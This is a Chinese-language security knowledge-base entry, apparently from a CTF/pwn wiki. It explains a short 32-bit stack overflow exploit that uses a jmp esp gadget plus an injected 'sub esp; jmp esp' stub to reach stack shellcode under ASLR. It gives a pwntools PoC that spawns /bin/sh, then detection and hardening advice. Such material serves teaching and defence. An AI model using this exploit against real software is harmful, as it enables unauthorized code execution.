---
id: binary-pwn-stack-short-overflow-injected-sub-esp-jmp-esp-stub-shellcode
title: 短溢出仅 14 字节可控且 ASLR 开启：返回地址填 jmp esp，返回槽后注入 sub esp,X; jmp esp 指令桩把 esp 退回栈上 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: short-overflow-injected-esp-adjust-stub-jmp-esp-shellcode
tags:
- pwn
- stack
- shellcode
- ret2shellcode
- jmp-esp
- aslr
- esp-adjust
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1219
  verified_at: '2026-12-14T05:51:04+08:00'
  notes: 已对照原文与全部46张截图核对：32位短溢出14字节可控，jmp esp后接sub esp,0x28;jmp esp指令桩退回栈上shellcode；已清理题目二进制名并修正未定义变量；原文无版本信息
url: /docs/binary/pwn/stack/binary-pwn-stack-short-overflow-injected-sub-esp-jmp-esp-stub-shellcode/
draft: false
kb_aliases:
- 注入指令桩调节 esp
- sub esp; jmp esp
- 短溢出 ret2shellcode
- 14 字节溢出利用
---

## 一句话结论

32 位程序栈溢出可控字节极少（本例 50 字节读入 0x20 缓冲、仅 14 字节可控）、NX 关闭但 ASLR 开启时，可把 shellcode 放在缓冲区开头，返回地址填程序内 `jmp esp` gadget，并在返回地址之后注入一小段 `sub esp, X; jmp esp` 机器码作为指令桩：`ret` 后 esp 指向桩，桩把 esp 按固定相对偏移退回 shellcode 起点再跳过去执行，全程无需知道栈地址。

## 原理

- `ret` 从栈上弹出返回地址后，esp 指向返回槽的下一条（即返回地址之后紧跟的字节）。此时 esp 已经越过放在缓冲区开头的 shellcode，直接 `jmp esp` 会执行返回槽之后的桩而不是 shellcode。
- 栈可执行（NX off）时，返回槽之后的字节可以作为代码执行：写入 `sub esp, X; jmp esp`（x86 机器码 `83 EC XX FF E4`）。`sub esp, X` 把 esp 向低地址回退固定字节数，X = 桩起始地址与 shellcode 起始地址之差；栈上相对偏移固定，ASLR 随机化整段栈不影响该差值。
- 回退后 `jmp esp` 使 eip 落到 shellcode 首字节，shellcode 在栈上原地执行。
- 因为只依赖"非 PIE 的 jmp esp 地址 + 栈内相对偏移"，该手法在 ASLR 开启、又没有足够空间构造 ROP 时特别适用。
- 前提是 NX 关闭：栈上的 shellcode 与指令桩都需要栈页可执行。

## 触发条件

- 32 位 ELF，NX off、无 PIE（`jmp esp` gadget 地址固定）；
- 栈溢出可控字节不足以拼出 ROP 链（本例读 50 字节、缓冲区 0x20 + saved ebp，仅 14 字节）；
- shellcode 能放在返回地址之前的缓冲区内，返回地址之后的溢出余量能容纳 5 字节指令桩；
- 无需栈地址泄漏。

## 利用步骤

1. checksec 确认 NX off、非 PIE；在二进制中找 `jmp esp` gadget（本例 0x08048504）。
2. 计算布局：缓冲区 0x20，saved ebp 4 字节，返回地址在偏移 36；payload 总长 50 字节。
3. 布置：shellcode 放在缓冲区开头；填充到偏移 36；返回地址写 `p32(jmp_esp)`；其后紧跟 `asm('sub esp, X; jmp esp')` 指令桩。
4. 计算 X：ret 后 esp = 桩起始地址，X = 桩起始地址 - shellcode 起始地址（本例桩在偏移 40，shellcode 在 0，故 X=0x28）。
5. 触发溢出，程序 ret 到 jmp esp → 执行桩 → 回退 esp → 跳入 shellcode 执行。

## PoC

```python
from pwn import *
context.arch = 'i386'
io = process('./vuln')
shellcode = asm(shellcraft.sh())            # 或文中 23 字节 execve('/bin/sh') shellcode
stub = asm('sub esp, 0x28; jmp esp')        # X 按实际布局重算
jmp_esp = 0x08048504
payload = shellcode + b'b' * (36 - len(shellcode)) + p32(jmp_esp) + stub
io.sendlineafter('?\n', payload)
io.interactive()
```

## 变体与关联

- 若 ret 后 esp 恰好已指向 shellcode（shellcode 位于返回地址之后），无需指令桩，直接 `jmp esp` 即可，即经典 ret2shellcode。
- 若 NX 开启，需先 mprotect/栈迁移把可执行页准备好（见 [[binary-pwn-stack-pivot-leave-ret-bss]]）；若寄存器残留指向缓冲区，可用 `call eax` 类 ret2reg（见 [[binary-pwn-stack-ret2reg-call-eax-stack-shellcode]]）。
- 64 位对应 `jmp rsp` + `sub rsp, X` 指令桩，思路相同但需保证栈 16 字节对齐与可执行页。

## 检测与防御

- 加固：开启 NX（栈不可执行）即可让该手法失效；PIE 使 `jmp esp` 地址不可预测；ASLR 单独不足以防御相对偏移跳转。
- 检测：崩溃/执行点 eip 落在栈地址段；栈上出现 `83 EC .. FF E4` 等指令桩字节序列。
- 防御：CET/Shadow Stack 阻止 ret 到非调用点；编译器栈保护（canary）阻断溢出。
